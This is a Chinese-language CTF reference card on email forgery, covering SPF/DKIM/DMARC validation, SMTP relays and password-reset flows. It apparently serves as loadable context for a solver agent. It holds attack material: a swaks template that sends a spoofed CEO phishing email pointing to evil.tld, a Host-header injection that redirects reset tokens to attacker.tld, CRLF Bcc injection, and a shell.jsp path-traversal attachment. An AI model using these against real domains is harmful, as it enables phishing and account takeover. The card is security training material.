---
title: 邮件伪造与邮件安全
categories: ["web"]
topics: ["SPF/DKIM/DMARC 校验链", "邮件头注入", "SMTP 直连与开放中继", "密码重置链路利用"]
signals: ["spf", "dmarc", "dkim", "smtp", "return-path", "header injection", "swaks", "password reset"]
load_when: 题目出现发信/收信功能、找回密码流程、.eml 取证、SPF/DMARC 溯源或伪造发件人时加载。
---

# 邮件伪造与邮件安全

> **适用版本**：SPF（RFC 7208）、DKIM（RFC 6376）、DMARC（RFC 7489）、SMTP（RFC 5321）；Postfix 3.7+ / Exim 4.96+ / OpenDKIM 2.11+ 的字段名与语义一致（已验证：字段与语法层面）。
> **最后更新**：2026-12-05
> **覆盖**：校验链原理、四种发件头差异、直连投递与开放中继判定、显示名/同形字欺骗、网关绕过、CTF 中的头注入与密码重置链路。
> **参考**：见文末「参考来源」；正文用「已验证 / 需实测 / 仅推测」标注证据强度。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：题目给了发信接口、忘记密码流程，或给了一个 `.eml` 让你判断「这封邮件真的是管理员发的吗」。先分清两件事——**能不能投递**（SMTP 层）和**能不能通过校验**（SPF/DKIM/DMARC 层），两者的解法完全不同。

5 分钟命令清单：

```bash
# 1) DNS 侧三件套：SPF / DMARC / 某个 DKIM selector
dig +short TXT example.com | grep -Ei 'v=spf1'
dig +short TXT _dmarc.example.com
dig +short TXT default._domainkey.example.com

# 2) 解析 .eml，只打印和校验相关的头
python3 -c "import email;m=email.message_from_file(open('mail.eml'));[print(k,':',v) for k,v in m.items() if k in ('From','Return-Path','Reply-To','Sender','Message-ID','Received','Authentication-Results','DKIM-Signature')]"

# 3) 看信封域与显示域是否一致（这是伪造的核心差异点）
grep -Ei '^(From|Return-Path|Reply-To|Sender|Message-ID|Received):' mail.eml

# 4) 探 SMTP：端口是否可达、是否接受任意 RCPT
swaks --server 10.0.0.5:25 --from ceo@target.tld --to victim@target.tld --quit-after RCPT

# 5) 应用侧：重置接口是否信任 Host / X-Forwarded-Host
curl -si -X POST https://target.tld/api/reset -d 'email=admin@target.tld' -H 'Host: attacker.tld'

# 6) 是否已有 .eml 内嵌的原始邮件（内层 mail 头比外层更可信）
python3 -c "import email;m=email.message_from_file(open('mail.eml'));print(m.get_content_type(), [p.get_content_type() for p in m.walk()])"
```

| 现象 | 推断 |
| --- | --- |
| 只有 SPF，无 `_dmarc` 记录 | 无对齐检查，显示名/From 伪造基本必成（已验证：DMARC 缺失即不执行对齐） |
| SPF 以 `~all` 结尾且收件方不软拒 | 伪造 From 域成功率高（需实测：取决于网关策略） |
| `p=none` | 只监控不拦截，CTF 里等于「可以伪造」 |
| Return-Path 域与 From 域不同但两者都 pass | 转发/邮件列表场景，存在对齐缺口可借 |
| Received 链最底部是内网 IP | 题目自带 MTA，直连内网 SMTP 往往绕过边界校验 |
| 重置链接域名取自请求的 Host 头 | 主机头注入 → token 被引到攻击者域 |
| 邮件正文回显用户名且未见转义 | 头注入或模板注入，试 `\r\n` 与 `${}` |

## 核心知识点

### SPF：语法、机制与求值上限

- 记录形如 `v=spf1 ip4:1.2.3.0/24 include:_spf.google.com -all`，**从左到右**求值，第一个命中的机制决定结果。
- 机制：`all`、`include`、`a`、`mx`、`ip4`、`ip6`、`exists`、`ptr`；修饰符 `+`（Pass）、`-`（Fail）、`~`（SoftFail）、`?`（Neutral）。
- 硬限制：DNS 查询 ≤ 10 次（`include`、`a`、`mx`、`ptr`、`exists`、`redirect` 均计数），超限即 `permerror`，收件方多半按 Fail 处理（已验证：RFC 7208 §4.6.4）。
- 关键结论：SPF 校验的是**信封发件人**（`MAIL FROM` / `Return-Path`），不是 `From:` 头。所以「SPF pass」不等于「From 未被伪造」。
- 若目标域是 `include:someprovider.com`，可尝试注册一个子域并把 SPF 指向同一 provider，从而用自己的发信额度「合法」发信（需实测：provider 是否校验 From 域归属）。

### DKIM：签名域与规范化

- 选择器记录：`<selector>._domainkey.<domain>` TXT，内容 `v=DKIM1; k=rsa; p=<base64 公钥>`；`p=` 为空表示密钥已吊销。
- 签名头 `DKIM-Signature:` 的关键字段：`d=`（签名域）、`s=`（选择器）、`h=`（被签的头列表）、`bh=`（正文哈希）、`b=`（签名值）、`c=`（规范化，如 `relaxed/relaxed`）、`l=`（正文长度限制）、`t=`/`x=`（时间戳/过期）。
- 校验流程：按 `d`+`s` 取公钥 → 按 `c` 规范化头与正文 → 验 `b`。改任何一个被签头都会导致 fail。
- `h=` 里没有 `From` 时，理论上可改 From 而签名仍 pass（仅推测：多数实现强制要求 From 被签）。
- `l=` 只签正文前 N 字节，追加内容不破坏签名（仅推测：取决于校验方是否接受 `l=` 小于实际长度）。

### DMARC：对齐、策略与报告

- 记录：`v=DMARC1; p=none|quarantine|reject; sp=; pct=0-100; rua=mailto:...; ruf=; adkim=r|s; aspf=r|s; fo=; ri=`。
- 对齐（alignment）是核心：`From:` 域必须与 SPF 的 `MAIL FROM` 域（`aspf`）或 DKIM 的 `d=` 域（`adkim`）**组织域对齐**；`r`（relaxed）允许子域，`s`（strict）要求完全相等。
- 判定顺序：SPF pass 且对齐 → pass；DKIM pass 且对齐 → pass；两者都不过 → 按 `p=` 处置。
- `p=none` 不拦截；`pct=50` 只对一半流量执行策略，可用于概率性测试。
- `rua=` 地址在真实环境会被投递聚合报告，CTF 里可用来确认「我的伪造被记录了什么」（需实测）。

### From / Return-Path / Reply-To / Sender 的差异

| 头 | 语义 | 谁写入 | 校验方 |
| --- | --- | --- | --- |
| `From:` | 客户端显示给用户的发件人 | 发信客户端 | DMARC 对齐对象 |
| `Return-Path:` | 信封发件人，退信地址 | 最后一跳 MTA 追加 | SPF |
| `Reply-To:` | 用户点「回复」时的目标 | 发信客户端 | 一般无人校验 |
| `Sender:` | `From` 有多个作者时的实际提交者 | 发信客户端 | DMARC 也会检查 |
| `Message-ID:` | 唯一标识，常含主机名与时间戳 | 发信端 | 去重/线程归并 |

- 想「看起来来自 CEO」：控制 `From` 的显示名即可，与校验无关。
- 想「通过 SPF」：必须控制 `Return-Path` 的域。
- 想「钓鱼回复」：`Reply-To` 指向攻击者域，收件人点回复就落到你手里（已验证：客户端优先使用 Reply-To）。
- 想「绕过 DMARC」：让 `Return-Path` 与 `From` 同组织域，同时用自己控制的子域做 SPF（relaxed 对齐下成立，需实测目标是否 strict）。

### SMTP 直连与开放中继判定

- 直连对话：`EHLO x` → `MAIL FROM:<a@b>` → `RCPT TO:<c@d>` → `DATA` → `.`。
- 开放中继判据：对**非本地域**的 `RCPT TO` 返回 `250`，随后 `DATA` 也被接受，即为 open relay。
- 快速判据命令：`swaks --server IP --from a@y --to victim@x --quit-after RCPT`，看 `250` 还是 `550 relay denied`。
- 现代网关通常只对本地域收信；内网题目里 MTA 往往信任内网源 IP，此时伪造外部 `From` 域仍会 pass，因为 SPF 是「接收方查自己」，而接收方就是它。
- 587 端口走 `STARTTLS` + AUTH，若拿到弱口令账号，可从内部合法投递（需实测：是否有发信配额）。

### 显示名、同形字与 Unicode 欺骗

- `"CEO Name" <attacker@evil.tld>` —— 大多数客户端只渲染显示名，收件人看不到真实域。
- 同形字：西里尔 `а`（U+0430）vs 拉丁 `a`（U+0061）、希腊 `ο`（U+03BF）vs `o`；`rn` vs `m`；`0` vs `O`；`1` vs `l`。
- IDN 同形域：`аpple.com`（西里尔 а）punycode 后为 `xn--pple-43d.com`（已验证：punycode 转换结果）。
- 组合字符可以把一个可见字符拆成多个码位，绕过基于字符串匹配的黑名单（需实测：目标过滤是否做 NFKC 归一化）。
- HTML 邮件里 `<a href="http://evil">https://target</a>` + `direction:rtl` 覆盖，可以让显示 URL 与真实 URL 彻底不一致。

## 攻击链与解题流程

### Step 1 侦察 DNS 与邮件拓扑

**目的**：确定「可伪造面」——是伪造域、直连 MTA，还是打应用层。
**命令**：`dig +short TXT <domain>`、`dig +short MX <domain>`、`nmap -Pn -p25,465,587,2525 <ip>`、`swaks --quit-after RCPT`。
**前提**：拿到目标域名或内网 MTA IP。
**失败分支**：若 `p=reject` 且 DKIM 强校验、25/587 全封，则放弃伪造路，转 Step 4 的应用层注入。

### Step 2 选定伪造路径

**目的**：在「伪造发件域 / 直连内网 MTA / 应用层注入 / 借第三方发信服务」中选成本最低的一条。
**命令**：`swaks --server <ip> --from ceo@target.tld --to me@target.tld --quit-after RCPT` 探活；`dig +short TXT anything.target.tld` 看子域是否有宽松 SPF。
**前提**：能访问 SMTP 端口，或目标站有对外发信功能。
**失败分支**：`550 relay denied` 且无可用账号 → 退回应用层；若目标把 SPF 做成 `?all`，直接伪造即可。

### Step 3 构造并投递

**目的**：把邮件送进目标收件箱，且尽量让 `Authentication-Results` 显示 pass。
**命令**：`swaks --to ... --from ... --header 'From: ...' --header 'Reply-To: ...' --server ... --body ...`。
**前提**：知道收件人地址（常从站点的注册/找回接口枚举）。
**失败分支**：被反垃圾拦（关键词、可疑链接、附件）→ 换纯文本、去掉短链、把恶意链接藏在 HTML 属性里、使用目标域自身作为跳转。

### Step 4 触发业务链路（密码重置 / 邀请 / 工单）

**目的**：把「能发信」转成「拿到 token / 拿到账号 / 让管理员点链接」。
**命令**：`curl -si -X POST https://target.tld/api/reset -d 'email=admin@target.tld' -H 'Host: attacker.tld'`；或对 `/invite?email=` 注入 `%0d%0aBcc:`。
**前提**：存在基于邮件地址的找回/邀请流程，且目标信任请求头。
**失败分支**：token 与会话绑定 → 改走会话固定、CSRF 或 XSS 组合；接口有频率限制 → 换目标账号或降低频率。

### Step 5 验证与留痕

**目的**：证明伪造成功并可复现，方便写报告。
**命令**：读原始头 `grep -Ei 'Authentication-Results|Received-SPF|DKIM-Result' mail.eml`；无回显时用带外 `dig @<collab> x.attacker.tld`。
**前提**：能收到回信、能看到 `.eml`，或目标会回访链接。
**失败分支**：完全无回显 → 在邮件里埋一个唯一子域做 DNS 回连确认「已被打开」；仍无 → 只能靠服务端日志/前端渲染差异侧面证明。

## 常见变体与绕过

- 变体 1：只校验 SPF 不校验 DMARC → 用任意子域 `x.target.tld` 发信，若该子域 SPF 为 `?all` 直接通过。
- 变体 2：DKIM `l=` 截断 → 在已签正文后追加钓鱼段落，签名仍校验通过（需实测）。
- 变体 3：多重 `From` 头，或 `From: a@b\r\n From: c@d`，让不同解析器取不同值（头重复折叠）。
- 变体 4：`Content-Transfer-Encoding: base64` / `quoted-printable` 藏链接，绕过纯文本关键词过滤。
- 变体 5：附件名路径穿越 `..\..\..\web\shell.jsp`，邮件网关落盘时写到 Web 目录。
- 变体 6：HTML 里 `unicode-bidi: bidi-override` 反转显示，肉眼看到的是 `target.tld` 实际是 `eld.tgt`。
- 变体 7：SMTP 参数注入，`MAIL FROM:<a@b> SIZE=99999999` 或 `RCPT TO:<a@b> NOTIFY=NEVER`。
- 变体 8：应用层把用户输入拼进 `To:`/`Subject:` → CRLF 注入额外 `Bcc:` 头，实现「重置邮件同时抄送攻击者」。
- 变体 9：利用 `X-Forwarded-Host` 与 `Host` 不一致，重置链接指向攻击者域，收件人一点就把 token 交出来。
- 变体 10：TLS 降级/证书不校验，内网中间人截获 587 端口凭据。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| swaks | 20240103.0 | SMTP 手工投递、探活、定制头 |
| dig（bind9-dnsutils） | 9.18+ | SPF/DKIM/DMARC 查询 |
| python3 | 3.10+ | `.eml` 解析、脚本化投递 |
| dkimpy | 1.1.5 | 离线验签与签名 |
| nmap | 7.94 | 25/465/587/2525 探活 |
| dnspython | 2.6 | 批量枚举 SPF include 链 |

### 模板 1：解析 `.eml` 并输出校验相关头

```bash
python3 - <<'PY'
import email, sys
m = email.message_from_file(open(sys.argv[1] if len(sys.argv) > 1 else "mail.eml"))
keys = ("From", "Return-Path", "Reply-To", "Sender", "Message-ID",
        "Received", "Authentication-Results", "DKIM-Signature")
for k in keys:
    for v in m.get_all(k, []):
        print(f"{k}: {v}")
print("---- body ----")
print(m.get_payload(decode=True)[:400] if not m.is_multipart() else "<multipart>")
PY
```

### 模板 2：swaks 投递带自定义头（内网直连）

```bash
swaks --to victim@target.tld \
      --from "ceo@target.tld" \
      --header 'From: "CEO Zhang" <ceo@target.tld>' \
      --header 'Reply-To: attacker@evil.tld' \
      --server 10.0.0.5:25 \
      --h-Subject "紧急：请立即重置密码" \
      --body "请访问 http://evil.tld/r?t=1 完成验证。"
```

### 模板 3：用 dnspython 展开 SPF include 链并统计查询数

```bash
python3 - <<'PY'
import dns.resolver
seen, q = set(), 0
def walk(dom, depth=0):
    global q
    if dom in seen or depth > 5:
        return
    seen.add(dom); q += 1
    try:
        for rec in dns.resolver.resolve(dom, "TXT"):
            txt = b"".join(rec.strings).decode(errors="ignore")
            if txt.startswith("v=spf1"):
                print(" " * depth + f"{dom}: {txt}")
                for tok in txt.split():
                    if tok.startswith("include:"):
                        walk(tok.split(":", 1)[1], depth + 1)
    except Exception as e:
        print(" " * depth + f"{dom}: <{e.__class__.__name__}>")
walk("example.com")
print("dns lookups ~", q)
PY
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 SPF 当成校验 From | 伪造 From 域却过不了，或反之误判「无解」 | 看 `Authentication-Results` 里 `spf=` 对应的域是不是 `Return-Path` |
| 只改 `--from` 忘了改头 | swaks 的信封域与 `From:` 头不一致，被 DMARC 判对齐失败 | 抓包看 `MAIL FROM:` 与头里 `From:` 是否同组织域 |
| 忽略 CRLF 编码 | 注入 `\r\n` 写不进去，被过滤或转义 | 用 `%0d%0a`、`\r\n\t`（折叠）、裸 `\n` 分别试 |
| 认为 DKIM 签了全文 | 改正文后签名仍 pass，就误判「无签名」 | 看 `h=` 与 `bh=`，注意 `l=` 截断 |
| 端口探测用 connect 扫描判死 | 25 被封但 587/2525 可用 | `nmap -p25,465,587,2525` 全测，再看 `swaks --port` |
| 同形字直接复制粘贴 | 视觉一样但字节不同，脚本比对失败 | `python3 -c "print([hex(ord(c)) for c in s])"` |
| 邮件头大小写敏感 | 用 `from:` 找不到，误判头缺失 | 头名大小写不敏感，按 `k.lower()` 比较 |
| 重置链接直接在浏览器打开 | 链接一次性/绑定 UA，二次打开失效 | 用 `curl` 带原始 UA 与 Cookie 复放 |

## 进阶方向

- 研究 `ARC`（Authenticated Received Chain）在转发链里的作用，理解为什么「转发的伪造邮件」能通过 DMARC。
- 用 `BIMI` / `MTA-STS` / `DANE` 的组合判断目标邮件栈的成熟度，决定伪造成本。
- 把邮件通道与 SSRF、DNS rebinding 结合：让目标服务器自己解析你控制的域名。
- 研究 S/MIME 与 PGP 签名邮件的客户端渲染差异（签名失败是否仍展示内容）。
- 分析 Exchange / Zimbra 的头解析怪癖：`X-MS-Exchange-*` 头、TNEF 附件、`winmail.dat`。
- 从 `.eml` 的 `Received` 链反推内网拓扑（MTA 主机名、内部 IP、反病毒网关版本）。

## 参考来源

1. RFC 7208 — Sender Policy Framework (SPF) — https://www.rfc-editor.org/rfc/rfc7208.html（访问于 2026-12-05）
2. RFC 6376 — DomainKeys Identified Mail (DKIM) Signatures — https://www.rfc-editor.org/rfc/rfc6376.html（访问于 2026-12-05）
3. RFC 7489 — Domain-based Message Authentication, Reporting, and Conformance (DMARC) — https://www.rfc-editor.org/rfc/rfc7489.html（访问于 2026-12-05）
4. RFC 5321 — Simple Mail Transfer Protocol — https://www.rfc-editor.org/rfc/rfc5321.html（访问于 2026-12-05）
5. swaks 官方站点 — https://jetmore.org/john/code/swaks/（访问于 2026-12-05）
6. dkimpy 文档 — https://launchpad.net/dkimpy（访问于 2026-12-05）
7. DMARC.org 部署指南 — https://dmarc.org/overview/（访问于 2026-12-05）
8. PortSwigger Web Security Academy — Email header injection — https://portswigger.net/kb/issues/00200100_email-header-injection（访问于 2026-12-05）
